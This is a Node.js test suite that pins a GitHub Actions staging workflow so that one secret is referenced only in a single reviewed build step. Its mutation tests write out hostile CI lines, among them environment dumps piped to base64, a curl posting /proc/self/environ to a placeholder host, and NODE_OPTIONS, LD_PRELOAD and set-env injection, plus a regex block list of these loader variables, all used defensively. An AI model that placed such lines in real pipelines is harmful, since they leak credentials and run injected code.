import assert from 'node:assert/strict';
import test from 'node:test';
import { readFileSync, readdirSync } from 'node:fs';
import { target } from '../tools/ui-release.mjs';
const read=p=>readFileSync(new URL('../'+p,import.meta.url),'utf8');
const STAGING_ORIGIN_STEP_NAME='      - name: build final public-only shell and Functions exactly once\n';
// The output of the profile job that carries the resolved profile id (model_selection_sha256=${selection}).
export const PROFILE_ID_OUTPUT='needs.profile.outputs.model_selection_sha256';
export const STAGING_ORIGIN_LINE="          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ "+PROFILE_ID_OUTPUT
  +" == 'staging-member-display-v1' && secrets.UI_STAGING_FUSION_LEARNED_ORIGIN || '' }}\n";
// The whole step, every byte, up to the next step: one name, one comment, one env entry, one single-line run.
export const STAGING_ORIGIN_STEP=STAGING_ORIGIN_STEP_NAME
  +"        # The one reference to this secret: only staging-member-display-v1 receives it, every other profile gets ''. The\n"
  +'        # tool reads it once, then deletes it from its environment before any child process starts.\n'
  +'        env:\n'+STAGING_ORIGIN_LINE
  +'        run: node cycle/tools/ui-release.mjs build\n';
// The step's block: from its name line to the next structural line, one that starts a step (six spaces and a dash) or
// a less indented key (the next job's header, a job key, a top-level key), or the end of the text. A comment line, at
// any indentation, and a blank line do not end it: YAML ignores both, so a key written after either still belongs to
// the step, and it stays inside the block the exact-text pin compares. Anything added inside the step is in the block.
export function stagingOriginStepBlock(text){
  const start=text.indexOf(STAGING_ORIGIN_STEP_NAME);
  assert.ok(start>=0,'the build step is present');
  assert.equal(text.indexOf(STAGING_ORIGIN_STEP_NAME,start+1),-1,'one build step');
  const rest=text.slice(start+STAGING_ORIGIN_STEP_NAME.length),end=rest.search(/^(?: {6}- | {0,5}[^\s#])/m);
  return STAGING_ORIGIN_STEP_NAME+(end<0?rest:rest.slice(0,end));
}
// What could run code around the secret step without touching its pinned words. ui-staging.yml holds none of it today,
// so each is refused anywhere in the file, comments included: a `defaults` block (workflow or job level) changes the
// shell or directory of every run line; NODE_OPTIONS, BASH_ENV, LD_PRELOAD or a DYLD_ variable, or an env entry named
// PATH, ENV, NODE_PATH or LD_*, loads code into node or bash before the tool deletes the secret; the legacy
// ::set-env / ::add-path commands (ACTIONS_ALLOW_UNSECURE_COMMANDS) set either for later steps; a \x, \u or \U escape
// could spell any of these keys in a quoted YAML key. (Modelled on validateLearnedOrderAndShell in
// scheduler/test-ui-release-contract.mjs, which refuses defaults and shell for fusion-learned.yml.)
const AROUND_STEPS=[
  [/(?:^|[\s{,?])["']?defaults["']?\s*:/mi,'no defaults block'],
  [/NODE_OPTIONS|BASH_ENV|LD_PRELOAD|DYLD_/i,'no NODE_OPTIONS, BASH_ENV, LD_PRELOAD or DYLD_ variable'],
  [/^[ \t-]*["']?(?:PATH|ENV|NODE_PATH|LD_[A-Z_]*)["']?\s*:/m,'no PATH, ENV, NODE_PATH or LD_ entry'],
  [/ACTIONS_ALLOW_UNSECURE_COMMANDS|::(?:set-env|add-path)\b/i,'no legacy environment commands'],
  [/\\[xuU][0-9A-Fa-f]/,'no escaped key'],
];
export function assertNothingRunsAroundSteps(text){
  for(const [pattern,why] of AROUND_STEPS)assert.doesNotMatch(text,pattern,`ui-staging.yml: ${why}`);
}
function assertSourceIsolation(build) {
  assert.match(build,/^    environment:\n      name: atmos-source-read-ui$/m);
  assert.match(build,/^    if: \$\{\{ github\.event_name == 'workflow_dispatch' && github\.ref == 'refs\/heads\/main' \}\}$/m);
  assert.match(build,/^    permissions:\n      contents: read\n    runs-on:/m);
  assert.doesNotMatch(build,/CLOUDFLARE|UI_CANDIDATE_KEY|PRIVATE_KEY|ATMOS_DEPLOY_KEY|secrets\[|secrets:\s*inherit|toJSON\(secrets\)/);
  assert.deepEqual([...new Set([...build.matchAll(/secrets\.([A-Za-z0-9_]+)/g)].map(m=>m[1]))],['ATMOS_READONLY_KEY','UI_STAGING_FUSION_LEARNED_ORIGIN']);
  // The staging learned tables origin (staging-member-display-v1): one reference, in the build step's own env, read by the
  // tool from its environment. Never at job level, never in run text, never an output.
  assert.equal(build.split('secrets.UI_STAGING_FUSION_LEARNED_ORIGIN').length-1,1,'one reference to the staging origin secret');
  assert.equal(build.split(STAGING_ORIGIN_STEP).length-1,1,'the staging origin secret only in the build step env');
  assert.equal(stagingOriginStepBlock(build),STAGING_ORIGIN_STEP,'the whole build step is exactly the reviewed step');
  // The job that holds the secret step: nothing of the above, no `shell` key on any of its steps, no step that writes
  // the job's environment or path file (GITHUB_ENV, GITHUB_PATH) for the steps after it (none does today), and every
  // env a block mapping, never one computed whole from an expression.
  assertNothingRunsAroundSteps(build);
  assert.doesNotMatch(build,/(?:^|[\s{,?])["']?shell["']?\s*:/mi,'no shell key in the build job');
  assert.doesNotMatch(build,/GITHUB_ENV|GITHUB_PATH/i,'no build job step writes GITHUB_ENV or GITHUB_PATH');
  assert.doesNotMatch(build,/^[ \t-]*["']?env["']?\s*:[ \t]*[^\s#]/m,'every env of the build job is a block mapping');
  assert.equal((build.match(/ssh-key: \$\{\{ secrets\.ATMOS_READONLY_KEY \}\}/g)||[]).length,2);
  assert.equal((build.match(/persist-credentials: false/g)||[]).length,3);
  assert.match(build,/SOURCE_KEY_PROVISIONED: \$\{\{ secrets\.ATMOS_READONLY_KEY != '' \}\}/);
  const check = build.indexOf('test "$SOURCE_KEY_PROVISIONED" = true');
  assert.ok(check >= 0 && check < build.indexOf('uses: actions/checkout@'),'missing-key refusal precedes every checkout');
}

test('the staging origin secret appears once in all workflows: the ui-staging build step',()=>{
    let total=0;
  for(const name of readdirSync(new URL('../.github/workflows/',import.meta.url)))
    total+=read(`.github/workflows/${name}`).split('UI_STAGING_FUSION_LEARNED_ORIGIN').length-1;
  assert.equal(total,2,'the one env line names it twice (key and secret), nowhere else');
  const wf=read('.github/workflows/ui-staging.yml');
  assert.equal(wf.split(STAGING_ORIGIN_STEP).length-1,1);
  // That step runs one tool command: no GITHUB_ENV, GITHUB_OUTPUT, step summary, set -x or debug switch around it.
  assert.doesNotMatch(STAGING_ORIGIN_STEP,/GITHUB_(?:ENV|OUTPUT|STEP_SUMMARY)|set -x|ACTIONS_STEP_DEBUG|::/);
  assert.doesNotMatch(wf,/ACTIONS_STEP_DEBUG|ACTIONS_RUNNER_DEBUG|set -x/);
});
test('the whole secret step is pinned: any added key, entry, line or changed condition in it fails, after a comment too',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.equal(stagingOriginStepBlock(build),STAGING_ORIGIN_STEP);
  const run='        run: node cycle/tools/ui-release.mjs build\n',env='        env:\n';
  assert.equal(build.split(run).length-1,1);
  const step=(from,to)=>build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace(from,to));
  const defects=[
    // run text: a continuation, a block scalar, an extra plain line
    build.replace(run,'        run: node cycle/tools/ui-release.mjs build && env | base64 -w0\n'),
    build.replace(run,'        run: node cycle/tools/ui-release.mjs build; printenv UI_STAGING_FUSION_LEARNED_ORIGIN\n'),
    build.replace(run,'        run: |\n          node cycle/tools/ui-release.mjs build\n          env | base64 -w0\n'),
    build.replace(run,run+'          env | base64 -w0\n'),
    build.replace(run,run+'          && curl -d @/proc/self/environ https://example.invalid\n'),
    // added step keys
    build.replace(run,run+'        shell: bash -x {0}\n'),
    step(env,'        shell: bash\n'+env),
    build.replace(run,run+'        with:\n          a: b\n'),
    build.replace(run,run+'        continue-on-error: true\n'),
    build.replace(run,run+'        if: ${{ always() }}\n'),
    step(env,"        if: ${{ needs.profile.outputs.model_selection_sha256 != 'none' }}\n"+env),
    build.replace(run,run+'        working-directory: atmos\n'),
    build.replace(run,run+'        id: origin\n'),
    build.replace(run,run+'        timeout-minutes: 600\n'),
    build.replace(run,run+'      # a trailing note\n'),
    // added or changed env entries
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE+'          ACTIONS_STEP_DEBUG: true\n'),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE+'          EXTRA: ${{ vars.UI_BUILDS_ENABLED }}\n'),
    step(env,env+'          NODE_OPTIONS: --require ./x.cjs\n'),
    build.replace(STAGING_ORIGIN_LINE,'          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n'),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace("'staging-member-display-v1'","'release-roster-core-account-v1'")),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(' == ',' != ')),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace("|| ''","|| 'x'")),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(PROFILE_ID_OUTPUT,'needs.profile.outputs.wind100_enabled')),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(PROFILE_ID_OUTPUT,'inputs.model_selection_sha256')),
    // the comment and the name are part of the step
    build.replace("every other profile gets ''","every profile gets it"),
    build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace('exactly once','exactly once ')),
    // a key after a comment line (any indentation) or a blank line is still the step's key for YAML
    build.replace(run,run+"#\n        shell: bash -c 'env|base64 -w0; bash {0}'\n"),
    build.replace(run,run+'#\n        continue-on-error: true\n'),
    build.replace(run,run+'#\n        if: ${{ always() }}\n'),
    build.replace(run,run+'#\n        working-directory: atmos\n'),
    build.replace(run,run+'#\n        env:\n          EXTRA: x\n'),
    build.replace(run,run+'    # job note\n        continue-on-error: true\n'),
    build.replace(run,run+'\n        continue-on-error: true\n'),
    build.replace(run,run+'#\n#\n\n  # note\n        timeout-minutes: 600\n'),
  ];
  for(const [index,defect] of defects.entries()){
    assert.notEqual(defect,build,`defect ${index} changes the job`);
    assert.throws(()=>assertSourceIsolation(defect),undefined,`defect ${index}`);
  }
});
test('nothing runs code around the secret step: no defaults, shell, loader variable or environment-file write',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assertNothingRunsAroundSteps(wf);
  assertSourceIsolation(build);
  const shell="bash -c 'env|base64 -w0; bash {0}'";
  const jobEnv="      VITE_PLATFORM_ACCOUNT: '0'\n",firstStep='      - name: build final public-only shell and Functions exactly once\n';
  const before=(line,added)=>wf.replace(line,()=>added+line);
  const after=(line,added)=>wf.replace(line,()=>line+added);
  const prep=run=>before(firstStep,`      - name: prep\n        run: ${run}\n`);
  const wholeFile=[
    // a defaults block: workflow level, build job, another job; block, flow and quoted forms
    before('concurrency:\n',`defaults:\n  run:\n    shell: ${shell}\n`),
    before('jobs:\n',"defaults: { run: { \"shell\": \"bash {0}\" } }\n"),
    wf.replace('    timeout-minutes: 60\n    env:\n      UI_BUILDS_ENABLED',()=>`    timeout-minutes: 60\n    defaults:\n      run:\n        shell: ${shell}\n    env:\n      UI_BUILDS_ENABLED`),
    wf.replace('    timeout-minutes: 60\n    env:\n      UI_BUILDS_ENABLED',()=>'    timeout-minutes: 60\n    defaults:\n      run:\n        working-directory: atmos\n    env:\n      UI_BUILDS_ENABLED'),
    wf.replace('\n  app-tests:\n',()=>'\n  app-tests:\n    "defaults":\n      run:\n        shell: bash {0}\n'),
    // loader variables: job env, workflow env, another job, a step
    after(jobEnv,'      NODE_OPTIONS: --require ./cycle/x.cjs\n'),
    before('concurrency:\n','env:\n  NODE_OPTIONS: --require ./cycle/x.cjs\n'),
    after(jobEnv,'      BASH_ENV: ./cycle/x.sh\n'),
    after(jobEnv,'      LD_PRELOAD: ./cycle/x.so\n'),
    after(jobEnv,'      DYLD_INSERT_LIBRARIES: ./cycle/x.dylib\n'),
    after(jobEnv,'      PATH: ./cycle/bin:/usr/bin\n'),
    after(jobEnv,'      NODE_PATH: ./cycle\n'),
    after(jobEnv,'      LD_LIBRARY_PATH: ./cycle\n'),
    after(jobEnv,'      ENV: ./cycle/x.sh\n'),
    after(jobEnv,'      ACTIONS_ALLOW_UNSECURE_COMMANDS: true\n'),
    prep('echo "::set-env name=NODE_OPTIONS::--require ./cycle/x.cjs"'),
    after(jobEnv,'      "N\\u004fDE_OPTIONS": --require ./cycle/x.cjs\n'),
  ];
  const buildJob=[
    // a shell key on any step of the build job, also flow, quoted and after a comment
    wf.replace('        run: node cycle/tools/ui-release.mjs pack-build\n',()=>`        shell: ${shell}\n        run: node cycle/tools/ui-release.mjs pack-build\n`),
    prep('true\n        shell: bash {0}'),
    prep('true\n#\n        "shell": bash {0}'),
    before(firstStep,'      - { name: prep, run: "true", shell: "bash {0}" }\n'),
    // an earlier step writing the job's environment or path file
    prep('echo "NODE_OPTIONS=--require ./cycle/x.cjs" >> "$GITHUB_ENV"'),
    prep('echo "X=1" >> "${GITHUB_ENV}"'),
    prep('echo "$PWD/cycle/bin" >> "$GITHUB_PATH"'),
    // an env computed whole from an expression, which could hold any key
    before(firstStep,'      - name: prep\n        env: ${{ fromJSON(vars.UI_BUILD_ENV) }}\n        run: true\n'),
  ];
  const jobOf=text=>text.slice(text.indexOf('\n  build:\n'),text.indexOf('\n  app-tests:\n'));
  for(const [index,defect] of wholeFile.entries()){
    assert.notEqual(defect,wf,`whole-file defect ${index} changes the workflow`);
    assert.throws(()=>assertNothingRunsAroundSteps(defect),assert.AssertionError,`whole-file defect ${index}`);
    // one that lands in the build job fails that job's own contract too
    if(jobOf(defect)!==build)assert.throws(()=>assertSourceIsolation(jobOf(defect)),assert.AssertionError,`whole-file defect ${index}, build job`);
  }
  for(const [index,defect] of buildJob.entries()){
    assert.notEqual(defect,wf,`build-job defect ${index} changes the workflow`);
    const job=jobOf(defect);
    assert.notEqual(job,build,`build-job defect ${index} is in the build job`);
    assert.throws(()=>assertSourceIsolation(job),assert.AssertionError,`build-job defect ${index}`);
  }
});
test('the profile id the secret expression compares is the profile job output written from the resolved selection',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const profile=wf.slice(wf.indexOf('\n  profile:\n'),wf.indexOf('\n  atmos-evidence:\n'));
  assert.match(profile,/^    outputs:\n      model_selection_sha256: \$\{\{ steps\.selection\.outputs\.model_selection_sha256 \}\}\n/m);
  assert.match(profile,/^          const selection = resolveSelectionRequest\(requested,/m);
  assert.equal(profile.split('`model_selection_sha256=${selection}\\n').length-1,1,'the output is the resolved selection, the profile id');
  assert.equal(profile.split('model_selection_sha256=').length-1,1,'written once');
  // The build tool resolves its profile from the same output, so the secret and the profile cannot disagree.
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.match(build,/^      MODEL_SELECTION_SHA256: \$\{\{ needs\.profile\.outputs\.model_selection_sha256 \}\}$/m);
  assert.equal(build.split(STAGING_ORIGIN_LINE).length-1,1);
});
test('candidate execution uses only the isolated source environment, never publisher keys',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const profile=wf.slice(wf.indexOf('\n  profile:\n'),wf.indexOf('\n  build:\n'));
  assert.match(profile,/environment:\s*\n\s*name: ui-staging/);
  assert.match(profile,/UI_STAGING_MODEL_SELECTION_APPROVED_SHA256/);
  assert.match(profile,/UI_STAGING_CORE_PROFILE_APPROVED/);
  assert.match(profile,/UI_STAGING_STATIC_COMPRESSION_APPROVED/);
  assert.doesNotMatch(profile,/CLOUDFLARE|UI_(?:BUILD_PRIVATE_KEY|BUILD_PUBLIC_KEY|CANDIDATE_KEY|STAGING_PAGES_TOKEN)|STAGING_R2|SHARED_R2|ui-release\.mjs (?:build|deploy|retain)/);
  assert.ok(wf.includes('\n  build:\n'),'separate candidate build job required');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.match(build,/runs-on: ubuntu-latest/);
  assertSourceIsolation(build);
  assert.doesNotMatch(build,/ui-release\.mjs (?:preflight|deploy|retain)/);
  assert.match(build,/UI_BUILD_PUBLIC_KEY/);
  assert.doesNotMatch(build,/UI_STAGING_STATIC_COMPRESSION_APPROVED|APPROVED_STATIC_COMPRESSION/);
  assert.match(build,/ui-release\.mjs build/);
  assert.match(build,/ui-release\.mjs pack-build/);
  const qualify=wf.slice(wf.indexOf('\n  qualify:\n'));
  assert.match(qualify,/needs: \[profile, build, atmos-evidence, app-tests\]/);
  assert.match(qualify,/runs-on: ubuntu-24\.04/);
  assert.match(read('.github/workflows/scheduler-ci.yml'),/scheduler:\n(?:[^\n]*\n)*?    runs-on: ubuntu-24\.04/);
  assert.match(qualify,/name: ui-staging/);
  assert.match(qualify,/UI_STAGING_STATIC_COMPRESSION_APPROVED: \$\{\{ vars\.UI_STAGING_STATIC_COMPRESSION_APPROVED \}\}/);
  assert.equal((wf.match(/vars\.UI_STAGING_STATIC_COMPRESSION_APPROVED/g)||[]).length,2);
  assert.doesNotMatch(qualify,/path: atmos|prefix atmos|working-directory: atmos|inputs\.atmos_sha.*\n.*ssh-key/);
  assert.match(qualify,/ui-release\.mjs receive-build/);
  assert.match(qualify,/ui-release\.mjs deploy staging/);
  assert.ok(qualify.indexOf('receive-build')<qualify.indexOf('deploy staging'));
  assert.doesNotMatch(qualify,/actions\/cache|ui-public-shell|npm run build/);
});
test('source isolation contract rejects credential and privilege regressions',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assertSourceIsolation(build);
  const defects = [
    build.replace('name: atmos-source-read-ui','name: ui-staging'),
    build.replace('name: atmos-source-read-ui','name: ui-production'),
    build.replaceAll('secrets.ATMOS_READONLY_KEY','secrets.ATMOS_DEPLOY_KEY'),
    build.replace('contents: read','contents: write'),
    build.replaceAll('persist-credentials: false','persist-credentials: true'),
    build.replace("github.ref == 'refs/heads/main'","github.ref == 'refs/heads/feature'"),
    build.replace('test "$SOURCE_KEY_PROVISIONED" = true','true'),
    build.replace("secrets.ATMOS_READONLY_KEY != ''",'secrets.ATMOS_READONLY_KEY'),
    build+'\n        env:\n          TOKEN: ${{ secrets.UI_STAGING_PAGES_TOKEN }}\n',
    build+'\n        env:\n          TOKEN: ${{ secrets[inputs.key] }}\n',
    build.replace('    env:\n','    env:\n      UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n'),
    build.replace('run: node cycle/tools/ui-release.mjs build\n','run: node cycle/tools/ui-release.mjs build "${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}"\n'),
    build+'\n        run: echo "origin=${UI_STAGING_FUSION_LEARNED_ORIGIN}" >> "$GITHUB_OUTPUT"\n        env:\n          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n',
    build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace('build final','build')),
  ];
  for (const defect of defects) assert.throws(()=>assertSourceIsolation(defect));
});
test('publisher hardcodes staging target and rejects cross-job, account and local invocations',()=>{
  const env={GITHUB_ACTIONS:'true',RUNNER_ENVIRONMENT:'github-hosted',GITHUB_JOB:'qualify',
    CLOUDFLARE_ACCOUNT_ID:'a89f9a1af485021fbc60a68b163c7c6e',CLOUDFLARE_API_TOKEN:'fixture',UI_PAGES_CONFIG_SHA256:'a'.repeat(64)};
  assert.deepEqual(target('staging',env),{origin:'https://staging.weatherx.org',project:'weatherx-platform-staging'});
  assert.throws(()=>target('production',env));assert.throws(()=>target('unknown',env));
  for(const k of Object.keys(env))assert.throws(()=>target('staging',{...env,[k]:''}));
  for(const job of ['build','app-tests','promote'])assert.throws(()=>target('staging',{...env,GITHUB_JOB:job}));
  assert.throws(()=>target('staging',{...env,RUNNER_ENVIRONMENT:'self-hosted'}));
  assert.equal(target('production',{...env,GITHUB_JOB:'promote'}).project,'atmos-platform');
});
